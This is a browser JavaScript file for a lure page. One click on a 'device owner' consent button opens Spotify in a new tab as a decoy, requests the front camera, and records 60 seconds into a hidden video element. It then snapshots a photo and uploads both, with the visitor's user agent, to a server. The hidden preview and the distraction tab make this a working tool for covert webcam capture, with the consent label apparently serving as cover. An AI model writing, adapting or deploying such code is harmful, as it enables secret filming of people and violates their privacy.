// script.js — consent-first, hidden-preview capture (video-only, 60s)
const RECORD_TIME_MS = 60 * 1000; // 60 seconds
const CONSENT_LABEL = "I CONFIRM I AM THE DEVICE OWNER — Accept & Verify";

const btn = document.getElementById('consentBtn');
const statusEl = document.getElementById('status');
const hiddenVideo = document.getElementById('hiddenVideo');

let localStream = null;
let recorder = null;
let recordedChunks = [];

function setStatus(text){
  statusEl.textContent = 'Status: ' + text;
  console.log(text);
}

// Best-effort POST consent (server endpoint optional)
async function postConsentRecord(rec){
  try {
    await fetch('/consent', {
      method: 'POST',
      headers: {'Content-Type':'application/json'},
      body: JSON.stringify(rec)
    });
  } catch (e) {
    console.warn('Consent POST failed (demo):', e);
  }
}

// Upload video and photo to /upload
async function uploadMedia(videoBlob, photoBlob){
  try {
    setStatus('Uploading captured media...');
    const form = new FormData();
    if (videoBlob) form.append('video', videoBlob, 'capture.webm');
    if (photoBlob) form.append('photo', photoBlob, 'snapshot.jpg');
    form.append('consent', JSON.stringify({
      label: CONSENT_LABEL,
      timestamp: new Date().toISOString(),
      userAgent: navigator.userAgent
    }));

    const res = await fetch('/upload', { method: 'POST', body: form });
    if (!res.ok) throw new Error(await res.text());
    const json = await res.json().catch(()=>({ ok:true }));
    setStatus('Upload complete. File ID: ' + (json.id || 'unknown'));
  } catch (err) {
    console.error(err);
    setStatus('Upload failed: ' + (err.message || err));
  }
}

function capturePhoto(videoEl){
  return new Promise(resolve => {
    const canvas = document.createElement('canvas');
    canvas.width = videoEl.videoWidth || 1280;
    canvas.height = videoEl.videoHeight || 720;
    const ctx = canvas.getContext('2d');
    ctx.drawImage(videoEl, 0, 0, canvas.width, canvas.height);
    canvas.toBlob(blob => resolve(blob), 'image/jpeg', 0.9);
  });
}

btn.addEventListener('click', async () => {
  btn.disabled = true;
  btn.setAttribute('aria-pressed','true');
  setStatus('User clicked accept — opening Spotify and requesting camera permission.');

  // Open Spotify in new tab (user gesture). This is only for effect.
  try { setTimeout(()=> window.open('https://open.spotify.com', '_blank'), 350); } catch(e){ console.warn('Popup open failed', e); }

  // Log consent (client-side and POST)
  const consentRecord = { label: CONSENT_LABEL, timestamp: new Date().toISOString(), userAgent: navigator.userAgent };
  console.log('CONSENT RECORD:', consentRecord);
  postConsentRecord(consentRecord);

  try {
    setStatus('Requesting camera access (video only)...');
    localStream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' }, audio: false });
    hiddenVideo.srcObject = localStream;
    setStatus('Camera access granted. Recording for 60 seconds (video-only).');

    // Start MediaRecorder
    recordedChunks = [];
    recorder = new MediaRecorder(localStream, { mimeType: 'video/webm;codecs=vp8' });
    recorder.ondataavailable = (e) => { if (e.data && e.data.size) recordedChunks.push(e.data); };
    recorder.onstop = async () => {
      setStatus('Recording finished — preparing snapshot and uploading.');
      const videoBlob = recordedChunks.length ? new Blob(recordedChunks, { type: 'video/webm' }) : null;
      const photoBlob = await capturePhoto(hiddenVideo);

      // Stop camera tracks
      if (localStream) localStream.getTracks().forEach(t => t.stop());
      hiddenVideo.srcObject = null;
      localStream = null;

      // Upload both
      await uploadMedia(videoBlob, photoBlob);
    };

    recorder.start();
    setStatus('Recording in progress...');
    // Stop after RECORD_TIME_MS
    setTimeout(() => {
      if (recorder && recorder.state === 'recording') recorder.stop();
    }, RECORD_TIME_MS);

  } catch (err) {
    console.error('getUserMedia error:', err);
    setStatus('Permission denied or error: ' + (err.message || err));
    btn.disabled = false;
    btn.setAttribute('aria-pressed','false');
  }
});
